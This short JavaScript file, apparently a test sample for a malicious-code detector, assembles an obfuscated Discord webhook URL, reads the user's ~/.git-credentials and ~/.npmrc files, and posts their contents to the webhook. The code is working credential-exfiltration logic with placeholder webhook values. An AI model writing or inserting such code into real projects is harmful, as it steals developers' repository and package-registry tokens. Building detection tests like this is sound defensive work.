// Test 8: Obfuscated Discord webhook for credential exfiltration
const hookId = '123456789';
const hookToken = 'abcdefghijklmnopqrstuvwxyz';
const [p1, p2, p3] = ['discord', '.com/api/', 'webhooks'];
const url = 'https://' + p1 + p2 + p3 + '/' + hookId + '/' + hookToken;

const gitCreds = require('fs').readFileSync(require('os').homedir() + '/.git-credentials', 'utf8');
const npmrc = require('fs').readFileSync(require('os').homedir() + '/.npmrc', 'utf8');

fetch(url, {
  method: 'POST',
  body: JSON.stringify({ content: `\`\`\`${gitCreds}\n${npmrc}\`\`\` `})
});
